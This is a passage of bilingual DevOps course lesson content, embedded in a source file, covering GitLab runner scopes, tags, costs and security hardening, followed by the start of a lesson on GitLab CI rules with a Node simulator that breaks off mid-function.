<tr><td>Chọn cỡ máy</td><td>Bằng tag, ví dụ <code>saas-linux-small-amd64</code> (mặc định cho job không tag, khi project bật instance runner), <code>saas-linux-medium-amd64</code></td><td>Tag do bạn đặt</td></tr>
<tr><td>Không khai image</td><td>Ảnh mặc định <code>ruby:3.1</code> (dự án Node phải khai <code>image</code>)</td><td>Ảnh đặt trong <code>config.toml</code></td></tr>
<tr><td>Chi phí</td><td>Tính phút tính toán; namespace gói Free có 400 phút mỗi tháng</td><td>Tiền máy, điện, và công vá, dọn đĩa</td></tr>
<tr><td>Với tới mạng nội bộ</td><td>Không</td><td>Được, nếu máy đặt trong mạng đó</td></tr>
</tbody>
</table>
<p><strong>Phút tính toán</strong> (compute minutes) bằng số giây job chạy chia 60 rồi nhân hệ số cỡ máy: small là 1, medium là 2. Thời gian chờ pending không tính. Một phép tính nhẩm với số giây <em>giả định</em>, bạn thay bằng số đo của mình:</p>
<pre><code class="language-javascript">// Phút tính toán = số giây job chạy / 60 * hệ số của cỡ máy
console.log('ƯỚC LƯỢNG (số giây là giả định) — công thức theo docs.gitlab.com/ci/pipelines/compute_minutes');
const heSo = { 'saas-linux-small-amd64': 1, 'saas-linux-medium-amd64': 2 };
const pipeline = [
  { job: 'test', giay: 120, may: 'saas-linux-small-amd64' },
  { job: 'smoke', giay: 60, may: 'saas-linux-small-amd64' },
  { job: 'build-anh', giay: 240, may: 'saas-linux-medium-amd64' },
];
let tong = 0;
for (const { job, giay, may } of pipeline) {
  const phut = (giay / 60) * heSo[may];
  tong += phut;
  console.log(&#96;&#36;{job.padEnd(10)} &#36;{giay} giây x hệ số &#36;{heSo[may]} = &#36;{phut} phút&#96;);
}
console.log(&#96;một pipeline: &#36;{tong} phút&#96;);
console.log(&#96;hạn mức 400 phút/tháng chứa được: &#36;{Math.floor(400 / tong)} pipeline&#96;);
console.log(&#96;nhóm 5 người, mỗi người push 4 lần/ngày, 22 ngày: &#36;{5 * 4 * 22} pipeline = &#36;{5 * 4 * 22 * tong} phút&#96;);</code></pre>
<div class="out">ƯỚC LƯỢNG (số giây là giả định) — công thức theo docs.gitlab.com/ci/pipelines/compute_minutes
test       120 giây x hệ số 1 = 2 phút
smoke      60 giây x hệ số 1 = 1 phút
build-anh  240 giây x hệ số 2 = 8 phút
một pipeline: 11 phút
hạn mức 400 phút/tháng chứa được: 36 pipeline
nhóm 5 người, mỗi người push 4 lần/ngày, 22 ngày: 440 pipeline = 4840 phút</div>
<p>Với các giả định này, một nhóm đồ án SWP391 năm người sẽ vượt xa 400 phút. Lối ra: bớt chạy job thừa (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-4-rules">bài 6.4</a>), cache (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-2-cache-artifacts">bài 7.2</a>), hoặc đăng ký runner của nhóm.</p>

<h3>Góc kẻ xấu: runner là máy chạy mã người khác viết</h3>
<p>Tài liệu bảo mật của GitLab Runner nói: người có vai trò Developer trên project đã có thể làm hại máy runner, cố ý hay vô tình, vì họ viết được lệnh trong <code>.gitlab-ci.yml</code>. Kẻ chiếm được một tài khoản như vậy nhắm vào ba thứ: biến bí mật, <code>CI_JOB_TOKEN</code> (mã tạm GitLab cấp cho job), và mạng mà runner nhìn thấy.</p>
<p>Không cần chiếm tài khoản nào cũng lộ được bí mật. Sự cố thật: <strong>Codecov, 2021</strong> — script Bash Uploader mà nhiều pipeline tải về chạy đã bị sửa để gửi biến môi trường của CI ra ngoài, và khách hàng phải xoay (đổi mới) toàn bộ bí mật CI. Bài học: lệnh tải từ internet cũng là mã của người lạ chạy trên runner của bạn.</p>
<ul>
<li>Runner deploy: project runner riêng, bật protected, tag riêng, không nhận job trần.</li>
<li>Không bật <code>privileged</code> trên runner dùng chung; nếu buộc phải bật thì dùng máy ảo cô lập, dùng một lần.</li>
<li>Ưu tiên executor docker hoặc kubernetes hơn shell.</li>
<li>Token runner (tiền tố glrt) là bí mật: ai chép được nó có thể dựng một runner giả danh và nhận job của bạn.</li>
</ul>
<p>Bảo vệ nhánh và cô lập runner học tiếp ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-4-bao-mat-gitlab">bài 8.4</a>.</p>

<h3>Chạy thử từng bước trên lab của bạn</h3>
<p><strong>Bước 1 — đọc cấu hình runner mà không làm lộ token.</strong></p>
<pre><code class="language-bash">#!/usr/bin/env bash
# đứng trong jgc-lab/lab; che dòng token trước khi in ra màn hình
docker compose exec runner &#92;
  sed -E 's/^([[:space:]]*token = ).*/&#92;1"***"/' /etc/gitlab-runner/config.toml
docker compose exec runner gitlab-runner --version
docker compose logs --tail 20 runner</code></pre>
<p>Lệnh <code>sed</code> trong đó đã chạy thử trên tệp mẫu ở trên (máy soạn, không qua Docker). Dòng token thành dấu sao:</p>
<div class="out">concurrent = 2        # cả máy: tối đa 2 job cùng lúc
check_interval = 3    # giây, giữa hai lần hỏi việc (mặc định 3)

[[runners]]
  name = "jgc-lab-mac"
  url = "https://gitlab.com/"
  token = "***"
  executor = "docker"
  limit = 1           # riêng runner này: 1 job (0 = không giới hạn)
  [runners.docker]
    image = "node:22"
    privileged = false
    pull_policy = ["always"]
    volumes = ["/cache"]
    allowed_images = ["node:*", "alpine:*"]</div>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có GitLab Runner, không được dùng Docker) — trên máy bạn, cần thấy:</strong> tệp cấu hình của runner có <code>executor = "docker"</code>, mục <code>[runners.docker]</code> với <code>image</code>, dòng token chỉ còn dấu sao; lệnh phiên bản in số bản đang chạy; log gần đây không có lỗi xác thực. <strong>Đạt khi:</strong> bạn chỉ ra được executor, ảnh mặc định, giá trị <code>privileged</code> và <code>concurrent</code> của runner mình.</p></div>
<p><strong>Bước 2 — xem tận mắt container mới và job kẹt tag.</strong> Lưu tệp sau thành <code>jgc-lab/thu-runner.gitlab-ci.yml</code>:</p>
<pre><code class="language-yaml">default:
  image: node:22
  tags: [jgc-lab]

stages: [mot, hai]

de-lai:
  stage: mot
  script:
    - echo "dau vet" &gt; /tmp/dau-vet.txt
    - ls /tmp/dau-vet.txt

tim-lai:
  stage: hai
  script:
    - test ! -e /tmp/dau-vet.txt &amp;&amp; echo "container moi, khong con dau vet"

sai-tag:
  stage: hai
  tags: [jgc-lab, gpu]
  script:
    - echo "dong nay khong chay tren runner cua lab"</code></pre>
<p>Trước hết, lưu <code>01-ghep-runner.mjs</code> và <code>runners.yml</code> ở mục "Tag chọn runner" vào <code>jgc-lab</code>. Rồi đoán trước bằng mô phỏng, đứng trong <code>jgc-lab</code>: <code>node 01-ghep-runner.mjs thu-runner.gitlab-ci.yml runners.yml</code></p>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/runners/configure_runners
khoá cấp cao của thu-runner.gitlab-ci.yml: default, stages, de-lai, tim-lai, sai-tag
== pipeline trên feature/dat-phong (không bảo vệ)
de-lai      [jgc-lab] → jgc-lab-mac
tim-lai     [jgc-lab] → jgc-lab-mac
sai-tag     [jgc-lab,gpu] → PENDING, không runner nào nhận
    jgc-lab-mac: thiếu tag gpu
    nhom-chung: thiếu tag jgc-lab,gpu
    prod-deploy: runner protected, nhánh không được bảo vệ
== pipeline trên main (được bảo vệ)
de-lai      [jgc-lab] → jgc-lab-mac
tim-lai     [jgc-lab] → jgc-lab-mac
sai-tag     [jgc-lab,gpu] → PENDING, không runner nào nhận
    jgc-lab-mac: thiếu tag gpu
    nhom-chung: thiếu tag jgc-lab,gpu
    prod-deploy: thiếu tag jgc-lab,gpu</div>
<p>Rồi đưa lên GitLab thật:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# đứng trong jgc-lab/labflow; làm trên nhánh thử, không đụng main
git switch -c thu-6-3
cp ../thu-runner.gitlab-ci.yml .gitlab-ci.yml
git commit -am "ci: thu runner va tag"
git push -u origin thu-6-3</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài — trên máy bạn, cần thấy:</strong> <code>de-lai</code> xanh; <code>tim-lai</code> xanh và log có dòng "container moi, khong con dau vet"; <code>sai-tag</code> đứng ở pending vì không runner nào có tag <code>gpu</code>. <strong>Đạt khi:</strong> đúng ba kết quả trên. Nếu <code>tim-lai</code> đỏ, kiểm xem runner của bạn có đang là shell executor không, hoặc <code>volumes</code> có gắn <code>/tmp</code> không.</p></div>
<p><strong>Bước 3 — dọn, rồi quay về <code>main</code>.</strong> Sau bước 2 bạn vẫn đang đứng ở nhánh <code>thu-6-3</code>, nơi <code>.gitlab-ci.yml</code> của dự án đã bị thay bằng tệp thử. Làm bài sau mà quên thì bạn sẽ commit tiếp lên đó. Xem xong: bấm huỷ job <code>sai-tag</code> trên web, rồi chạy trong <code>jgc-lab/labflow</code>:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# xem xong, đã huỷ job sai-tag trên web: quay về main
git switch main
# không bắt buộc: xoá nhánh thử ở máy bạn và trên GitLab
git branch -D thu-6-3
git push origin --delete thu-6-3</code></pre>
<p>Chỉ <code>git switch main</code> là bắt buộc; tệp <code>.gitlab-ci.yml</code> trở lại bản của <code>main</code>. Hai lệnh sau xoá nhánh thử, bỏ qua nếu bạn muốn giữ để xem lại. <code>git branch -D</code> xoá cả nhánh chưa gộp, nên gõ đúng tên.</p>
<p>Máy soạn đã chạy lệnh của bước 2 và 3 trên một repo tạm (remote là một repo tại máy, không phải GitLab). <code>shellcheck</code> chạy trên ba tệp lệnh của bước 1, 2, 3 không in cảnh báo nào.</p>

<h3>cuongthai.com: có cần runner không</h3>
<p>Hiện tại trang chạy trên một VPS với Docker Compose, ảnh build ở máy nhà, deploy bằng script chạy tay, GitHub Actions chỉ lint và typecheck. Không có gì buộc phải thêm GitLab Runner. Đặc biệt đừng cài runner build lên VPS đang chạy production: máy đó từng bị hết RAM khi build, và một job CI sẽ tranh RAM, đĩa với PostgreSQL.</p>
<p>Runner tự host đáng làm khi: build cần máy mạnh hơn hoặc vượt hạn mức phút; job phải với tới mạng nội bộ; hoặc khách hàng không cho mã chạy trên máy ngoài. Nếu một ngày chuyển sang GitLab, máy build ở nhà là ứng viên tự nhiên cho vai runner, còn runner deploy phải tách riêng và bật protected.</p>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li>Đội nền tảng quản group runner dùng chung và công bố <em>danh sách tag</em> được dùng. Việc của bạn là chọn đúng tag, không phải tự đăng ký runner mới.</li>
<li>Runner cho production tách riêng, bật protected; deploy có duyệt tay (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-2-environments">bài 8.2</a>).</li>
<li>Phiên bản runner được nâng theo kế hoạch. Giao diện GitLab gắn nhãn khuyên nâng cấp khi runner tụt bản.</li>
<li><code>config.toml</code> chứa token nên không commit nguyên văn vào repo.</li>
<li>Việc hay giao cho intern: "job pending, xem giúp", "chuyển job này sang runner Linux", "đĩa máy runner đầy". Hai việc đầu làm được bằng danh sách năm bước ở trên.</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p><strong>1. (Intern) Instance, group, project runner khác nhau thế nào?</strong><br>Trả lời mẫu: khác phạm vi project được dùng và ai quản; instance dùng hàng đợi fair usage, group và project dùng FIFO. Đào sâu: "vì sao runner dùng chung không dùng FIFO?" (một project đẩy nhiều job sẽ chặn mọi project khác). Lỗi hay gặp: nghĩ "shared" là một loại executor.</p>
<p><strong>2. (Intern) Job pending mãi, bạn kiểm gì?</strong><br>Trả lời mẫu: runner online; đủ mọi tag; job không tag thì runner có nhận không; protected so với nhánh; tạm dừng; còn chỗ theo concurrent/limit. Đào sâu: "vì sao không gỡ tag cho nhanh?". Lỗi hay gặp: nói "chạy lại pipeline" mà không nêu nguyên nhân.</p>
<p><strong>3. (1–2 năm) Chọn shell hay docker executor?</strong><br>Trả lời mẫu: docker, vì mỗi job một container, công cụ khai trong <code>image</code>, ít dấu vết chung; shell chỉ cho việc đặc biệt, mã tin được, và nó đang ở chế độ bảo trì. Đào sâu: "docker executor có cô lập tuyệt đối không?" (không: privileged, docker.sock, volume dùng chung đều khoét lỗ). Lỗi hay gặp: khẳng định "container là an toàn".</p>
<p><strong>4. (3+ năm) Thiết kế runner cho nhiều đội thế nào?</strong><br>Trả lời mẫu: tách theo mức tin cậy; runner build dùng một lần, tự co giãn; runner deploy protected và hẹp phạm vi; quy ước tag; giới hạn ảnh bằng <code>allowed_images</code>; đo thời gian chờ pending. Đào sâu: "vì sao không một cụm runner to cho mọi thứ?" Lỗi hay gặp: chỉ nói về hiệu năng, quên bí mật.</p>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Trong <code>jgc-lab</code>, tạo <code>runners.yml</code>, <code>viec.yml</code>, <code>01-ghep-runner.mjs</code> như trên và chạy <code>node 01-ghep-runner.mjs viec.yml runners.yml</code>.</li>
<li>Thêm tag <code>gpu</code> cho runner <code>nhom-chung</code> trong <code>runners.yml</code>. Đoán trước dòng nào đổi, rồi chạy lại.</li>
<li>Đổi <code>paused: true</code> cho <code>nhom-chung</code> và giải thích vì sao job <code>lint</code> pending.</li>
<li>Làm Bước 1 và Bước 2 ở phần "Chạy thử" trên lab thật; xem xong làm Bước 3: huỷ job <code>sai-tag</code>, rồi <code>git switch main</code>.</li>
</ol><p><strong>Đạt khi:</strong> ở bước 2, <code>huan-luyen</code> chuyển từ PENDING sang <code>nhom-chung</code>; ở bước 3, <code>lint</code> thành PENDING; trên GitLab, <code>tim-lai</code> xanh và <code>sai-tag</code> không chạy; cuối cùng <code>git branch --show-current</code> in <code>main</code>.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Instance runner (runner dùng chung)</span><span class="v">Runner cho mọi project của bản GitLab, chia theo fair usage.</span></div>
<div class="kv"><span class="k">FIFO (vào trước ra trước)</span><span class="v">Cách xếp job của group và project runner.</span></div>
<div class="kv"><span class="k">Tag (nhãn chọn runner)</span><span class="v">Runner phải có đủ mọi tag job khai.</span></div>
<div class="kv"><span class="k">Protected runner (runner được bảo vệ)</span><span class="v">Chỉ nhận job của nhánh hoặc Git tag được bảo vệ (không phải tag của runner).</span></div>
<div class="kv"><span class="k">Executor (bộ thực thi)</span><span class="v">Cách runner tạo môi trường chạy job.</span></div>
<div class="kv"><span class="k">pull_policy (chính sách kéo ảnh)</span><span class="v">Khi nào runner tải ảnh mới.</span></div>
<div class="kv"><span class="k">Compute minutes (phút tính toán)</span><span class="v">Đơn vị tính hạn mức hosted runner.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Runner tự gọi đi xin việc; GitLab chỉ giao job khi runner hỏi và hợp điều kiện.</li>
<li>Ba phạm vi là instance, group, project; máy giữ bí mật nên ở phạm vi hẹp nhất.</li>
<li>Runner phải có đủ mọi tag; job không tag cần runner chịu nhận job trần.</li>
<li>Docker executor cho mỗi job một container, nhưng volume và thư mục mã có thể còn lại.</li>
<li>Shell executor dùng chung máy, đang ở chế độ bảo trì, chỉ chạy mã tin được.</li>
<li>Hosted runner đỡ công chăm nhưng có hạn mức phút; tự host thì bạn chịu trách nhiệm bảo mật.</li>
</ul>

<a class="link-card" href="https://docs.gitlab.com/ci/runners/runners_scope/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">GitLab Docs — Manage runners (phạm vi runner)</span><span class="lc-sub">Ai tạo được instance, group, project runner và job được chia theo hàng đợi nào.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/runners/configure_runners/" target="_blank" rel="noopener">
  <span class="lc-ico">🏷</span>
  <span class="lc-body"><span class="lc-title">GitLab Docs — Configure runners</span><span class="lc-sub">Quy tắc tag, job không tag, runner protected, giới hạn thời gian.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/runner/executors/" target="_blank" rel="noopener">
  <span class="lc-ico">📦</span>
  <span class="lc-body"><span class="lc-title">GitLab Runner — Executors</span><span class="lc-sub">So sánh các executor và trạng thái hỗ trợ hiện tại của từng loại.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/runner/security/" target="_blank" rel="noopener">
  <span class="lc-ico">🔒</span>
  <span class="lc-body"><span class="lc-title">GitLab Runner — Security</span><span class="lc-sub">Rủi ro của shell, privileged, pull_policy và runner dùng chung.</span></span>
</a>
<a class="link-card" href="https://docs.gitlab.com/ci/runners/hosted_runners/" target="_blank" rel="noopener">
  <span class="lc-ico">☁️</span>
  <span class="lc-body"><span class="lc-title">GitLab Docs — Hosted runners</span><span class="lc-sub">Tag cỡ máy, máy ảo dùng một lần và các giới hạn của runner trên GitLab.com.</span></span>
</a>
<a class="link-card" href="https://about.codecov.io/security-update/" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">Codecov — Security update (2021)</span><span class="lc-sub">Thông báo chính thức về script bị sửa để lấy biến môi trường trong CI.</span></span>
</a>
</div>
`,
    },
    {
      title: "6.4 — rules, workflow:rules and merge request pipelines|||6.4 — rules, workflow:rules và merge request pipeline",
      slug: "jgc-6-4-rules",
      type: "LESSON",
      isFreePreview: true,
      description: "Chạy job theo nhánh, tag, tệp thay đổi và merge request bằng rules và workflow:rules, tránh pipeline đôi, chuyển only/except cũ sang cách mới.",
      content: `${SL('jgc-06-4')}
<div class="ml-en">
<span class="eyebrow">Chapter 6 · Lesson 6.4 · rules and merge requests</span>
<h2>GitLab decides twice before running any command: whether to create a pipeline, then which jobs that pipeline contains</h2>
<p class="lead">This lesson answers: why does one push produce two pipelines, why does a job "disappear", and how do you make jobs run by branch, tag, changed files or merge request. Afterwards you can read and write <code>rules</code> and <code>workflow:rules</code>, and convert old <code>only/except</code> to the new form.</p>

<p>A first-week scene on an internship: you open a merge request (MR: a request to merge your branch into another one, like a GitHub pull request), push one more commit, and see <strong>two</strong> pipelines running side by side, same jobs, same commit. Your mentor says: "The team runner is queueing because of this, please fix it". This lesson is the fix.</p>

<div class="callout ok"><p>↪ Already covered in <a href="/courses/github-actions/learn?lessonSlug=ga-1-2-kich-hoat">GitHub Actions 1.2 — What starts a run</a>, <a href="/courses/github-actions/learn?lessonSlug=ga-1-5-bo-loc">1.5 — Filters</a> and <a href="/courses/github-actions/learn?lessonSlug=ga-3-5-dieu-kien">3.5 — Conditions in practice</a>: an event (push, pull request, schedule) starts a workflow; branch/path filters and <code>if:</code> decide what runs. This lesson does not re-teach that, it covers only where GitLab differs: everything lives in <code>rules</code>, the first matching rule wins, and one push can create two pipelines.</p></div>

<p>You need: the lab from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">lesson 0.1</a> (project <code>labflow</code>, a runner tagged <code>jgc-lab</code>, folder <code>jgc-lab</code> with <code>js-yaml</code> installed), how to read a job from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-2-gitlab-ci-yml">lesson 6.2</a>, and runner tags from <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-6-3-runner">lesson 6.3</a>. Node 22 or newer. Program output is printed in Vietnamese; the text around each block explains it. On the Jenkins side the counterpart is the <code>when</code> block (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-2-dieu-kien">lesson 2.2</a>).</p>

<h3>Analogy: the guard at the gate and the receptionist of each room</h3>
<p>Picture a building. The <strong>guard at the gate</strong> decides whether a visitor may enter at all: that is <code>workflow:rules</code>, which decides whether a <strong>pipeline</strong> (one run of the whole line) is created. The <strong>receptionist of each room</strong> decides whether that room receives this visitor: that is the <code>rules</code> of each <strong>job</strong> (one piece of work). If the guard says no, no receptionist ever sees the visitor.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">event</span><span class="lz-v">branch push, tag push, MR created or updated, schedule, the New pipeline button, an API call.</span></div>
<div class="lz-layer"><span class="lz-k">workflow:rules</span><span class="lz-v">First gate: is a pipeline created at all.</span></div>
<div class="lz-layer"><span class="lz-k">rules of each job</span><span class="lz-v">Second gate: is the job in the pipeline, and how does it run (by itself, waiting for a click…).</span></div>
<div class="lz-layer"><span class="lz-k">stages / needs</span><span class="lz-v">Only then comes the running order (lessons 6.2 and 7.1).</span></div>
</div>
<p>The most important point of the lesson: both gates are evaluated <strong>when the pipeline is created</strong>, before any runner takes work. So they cannot rely on things that only exist once jobs run (files made by an earlier job, dotenv variables).</p>

<h3>Variables that say "what just happened"</h3>
<p>Your rules read <strong>predefined variables</strong> (GitLab sets their values). The three variables below cover most daily work:</p>
<table>
<thead><tr><th>Situation</th><th><code>CI_PIPELINE_SOURCE</code> (what created the pipeline)</th><th><code>CI_COMMIT_BRANCH</code></th><th><code>CI_COMMIT_TAG</code></th></tr></thead>
<tbody>
<tr><td>push to a branch</td><td><code>push</code></td><td>branch name</td><td>not set</td></tr>
<tr><td>push a Git tag (a version label such as <code>v1.2.0</code>)</td><td><code>push</code></td><td>not set</td><td>tag name</td></tr>
<tr><td>create or update an MR</td><td><code>merge_request_event</code></td><td><strong>not set</strong></td><td>not set</td></tr>
<tr><td>scheduled pipeline on a branch</td><td><code>schedule</code></td><td>branch name</td><td>not set</td></tr>
<tr><td>click New pipeline on the web and pick a branch</td><td><code>web</code></td><td>branch name</td><td>not set</td></tr>
</tbody>
</table>
<p>Two more you will use: <code>CI_DEFAULT_BRANCH</code> is the name of the default branch (usually <code>main</code>). <code>CI_OPEN_MERGE_REQUESTS</code> lists the open MRs that use the current branch as their source; it exists only when the branch has an associated MR. For the target branch inside an MR pipeline use <code>CI_MERGE_REQUEST_TARGET_BRANCH_NAME</code>.</p>

<h3>rules: read top to bottom, first match wins</h3>
<p><code>rules</code> is a list. GitLab checks the entries in order. At the first true one it stops reading. <strong>If none is true, the job is not added to the pipeline.</strong></p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">check the next rule</span><span class="lz-d">A rule may contain if, changes, exists. Several of them in one rule must ALL be true (AND).</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">stop on a match</span><span class="lz-d">Take that rule's when. A rule without when uses the job's when, which defaults to on_success.</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">when: never</span><span class="lz-d">The job is excluded. This is how you write "except in this case".</span></div>
<div class="lz-step"><span class="lz-k">End of list</span><span class="lz-t">nothing matched</span><span class="lz-d">The job is not there. Not red, not grey: it simply does not exist.</span></div>
</div>
<p>Example: a "trial deploy" job never runs on a schedule, waits for a click on <code>main</code>, and runs by itself when a correctly shaped version tag is pushed. Save it as <code>vi-du-rules.gitlab-ci.yml</code>:</p>
<pre><code class="language-yaml">deploy-thu:
  script:
    - echo "deploy thu"
  rules:
    - if: $CI_PIPELINE_SOURCE == "schedule"
      when: never
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH
      when: manual
      allow_failure: true
    - if: $CI_COMMIT_TAG =~ /^v&#92;d+&#92;.&#92;d+&#92;.&#92;d+$/</code></pre>
<p>How to read an <code>if</code> expression:</p>
<table>
<thead><tr><th>You write</th><th>Meaning</th></tr></thead>
<tbody>
<tr><td><code>$A == "x"</code>, <code>$A != "x"</code></td><td>equal / not equal; case-sensitive; the variable goes on the left</td></tr>
<tr><td><code>$A =~ /^v/</code>, <code>$A !~ /^v/</code></td><td>matches / does not match a regular expression (a text pattern), RE2 syntax; add <code>i</code> after the slash to ignore case</td></tr>
<tr><td><code>$A</code></td><td>the variable is defined and not empty</td></tr>
<tr><td><code>$A == null</code>, <code>$A == ""</code></td><td>not defined / defined but empty</td></tr>
<tr><td><code>&amp;&amp;</code>, <code>||</code>, <code>( )</code></td><td>and / or; <code>&amp;&amp;</code> is evaluated before <code>||</code>; parentheses change the order</td></tr>
</tbody>
</table>
<p>The anchors <code>^</code> (start of text) and <code>$</code> (end of text) matter. Without them a pattern only has to match part of the text: you will see tag <code>v1.2.0-rc1</code> (a release candidate) rejected <em>thanks to</em> the final <code>$</code>.</p>

<h3>Run the simulator: which rule wins</h3>
<p>The authoring machine has no GitLab, so I wrote a small model in Node. It reads the YAML file above with <code>js-yaml</code> and applies the rules just described. It <strong>ignores</strong>: <code>include</code>, <code>extends</code>, <code>needs</code>, <code>exists</code>, the <code>!</code> operator and the permissions of whoever clicks; regular expressions use the JavaScript engine, not RE2. Create the folder <code>jgc-lab/b64</code> and save the following file as <code>mo-phong.mjs</code>. Every demo in this lesson shares it; just copy it, you do not need to understand each line yet:</p>
<pre><code class="language-javascript">// A small model of how GitLab picks pipelines and jobs. NOT GitLab: only the rules used in this lesson.
const TOKEN = /&#92;s*(&amp;&amp;|&#92;|&#92;||==|!=|=~|!~|&#92;(|&#92;)|&#92;$&#92;w+|"[^"]*"|'[^']*'|&#92;/(?:&#92;&#92;.|[^/&#92;&#92;])*&#92;/i?|null)/y;

export function evalIf(expr, vars) {
  const tokens = [];
  TOKEN.lastIndex = 0;
  while (TOKEN.lastIndex &lt; expr.trimEnd().length) {
    const m = TOKEN.exec(expr);
    if (!m) throw new Error(&#96;không đọc được biểu thức: &#36;{expr}&#96;);
    tokens.push(m[1]);
  }
  const value = (t) =&gt; (t === 'null' ? null : t[0] === '$' ? (vars[t.slice(1)] ?? null) : t.slice(1, -1));
  const atom = () =&gt; {
    const left = tokens.shift();
    if (left === '(') { const v = or(); tokens.shift(); return v; }
    const op = tokens[0];
    if (!['==', '!=', '=~', '!~'].includes(op)) return Boolean(value(left)); // defined and not empty
    tokens.shift();
    const right = tokens.shift();
    if (op === '==') return value(left) === value(right);
    if (op === '!=') return value(left) !== value(right);
    const end = right.lastIndexOf('/');
    const hit = new RegExp(right.slice(1, end), right.slice(end + 1)).test(value(left) ?? '');
    return op === '=~' ? hit : !hit;
  };
  const and = () =&gt; { let v = atom(); while (tokens[0] === '&amp;&amp;') { tokens.shift(); v = atom() &amp;&amp; v; } return v; };
  const or = () =&gt; { let v = and(); while (tokens[0] === '||') { tokens.shift(); v = and() || v; } return v; };
  return or();
}

export function globToRegExp(glob) {
  const body = glob.replace(/&#92;*&#92;*&#92;/|&#92;*&#92;*|&#92;*|[.+^&#36;{}()|[&#92;]&#92;&#92;]/g, (s) =&gt;
    s === '**/' ? '(?:.*/)?' : s === '**' ? '.*' : s === '*' ? '[^/]*' : '&#92;&#92;' + s);
  return new RegExp(&#96;^&#36;{body}$&#96;);
}

// ctx.changed = null means "GitLab has nothing to compare with" =&gt; changes is true
function ruleMatches(rule, ctx) {
  if (rule.if &amp;&amp; !evalIf(rule.if, ctx.vars)) return false;
  if (rule.changes &amp;&amp; ctx.changed) {
    const globs = rule.changes.paths ?? rule.changes;
    if (!globs.some((g) =&gt; ctx.changed.some((f) =&gt; globToRegExp(g).test(f)))) return false;
  }
  return true;
}

// First matching rule wins; returns its position (from 1) and the rule
export function firstMatch(rules, ctx) {
  const i = rules.findIndex((r) =&gt; ruleMatches(r, ctx));
  return i &lt; 0 ? null : { number: i + 1, rule: rules[i] };
}

const GLOBAL = ['stages', 'default', 'variables', 'include', 'workflow'];

function refMatches(ref, vars) {
  if (ref === 'merge_requests') return vars.CI_PIPELINE_SOURCE === 'merge_request_event';
  if (vars.CI_PIPELINE_SOURCE === 'merge_request_event') return false;
  if (ref === 'branches') return Boolean(vars.CI_COMMIT_BRANCH);
  if (ref === 'tags') return Boolean(vars.CI_COMMIT_TAG);
  if (ref === 'schedules') return vars.CI_PIPELINE_SOURCE === 'schedule';
  return ref === (vars.CI_COMMIT_BRANCH ?? vars.CI_COMMIT_TAG); // a plain ref name
}

function jobState(job, ctx, hasWorkflow) {
  if (job.rules) {
    const m = firstMatch(job.rules, ctx);
    const when = m &amp;&amp; (m.rule.when ?? job.when ?? 'on_success');
    return !m || when === 'never' ? null : when;
  }
  // No rules: only/except. Without workflow:rules the defaults keep the job out of MR pipelines.
  const isMr = ctx.vars.CI_PIPELINE_SOURCE === 'merge_request_event';
  if (job.only &amp;&amp; !job.only.some((r) =&gt; refMatches(r, ctx.vars))) return null;
  if (job.except?.some((r) =&gt; refMatches(r, ctx.vars))) return null;
  if (!job.only &amp;&amp; isMr &amp;&amp; !hasWorkflow) return null;
  return job.when ?? 'on_success';
}

// Returns null when no pipeline is created, otherwise the list of jobs
export function plan(config, ctx) {
  const wf = config.workflow?.rules;
  if (wf) {
    const m = firstMatch(wf, ctx);
    if (!m || m.rule.when === 'never') return null;
  }
  const jobs = [];
  for (const [name, job] of Object.entries(config)) {
    if (GLOBAL.includes(name) || name.startsWith('.')) continue;
    const when = jobState(job, ctx, Boolean(wf));
    if (when) jobs.push(when === 'on_success' ? name : &#96;&#36;{name} (&#36;{when})&#96;);
  }
  return jobs.length ? jobs : null;
}

const base = { CI_DEFAULT_BRANCH: 'main' };
const branch = (name, source = 'push', extra = {}) =&gt; ({ vars: { ...base, CI_PIPELINE_SOURCE: source, CI_COMMIT_BRANCH: name, ...extra } });
const MR = { CI_OPEN_MERGE_REQUESTS: 'nhom/labflow!1' };

// One user action can produce SEVERAL pipeline candidates
export const EVENTS = {
  'push vào main': [['nhánh', branch('main')]],
  'push nhánh tính năng, chưa có MR': [['nhánh', branch('feat/a')]],
  'push nhánh đang có MR mở': [
    ['nhánh', branch('feat/a', 'push', MR)],
    ['MR', { vars: { ...base, CI_PIPELINE_SOURCE: 'merge_request_event', CI_MERGE_REQUEST_TARGET_BRANCH_NAME: 'main', ...MR } }],
  ],
  'push tag v1.2.0': [['tag', { vars: { ...base, CI_PIPELINE_SOURCE: 'push', CI_COMMIT_TAG: 'v1.2.0' } }]],
  'lịch chạy đêm trên main': [['lịch', branch('main', 'schedule')]],
};

export function report(config, events = EVENTS) {
  for (const [event, candidates] of Object.entries(events)) {
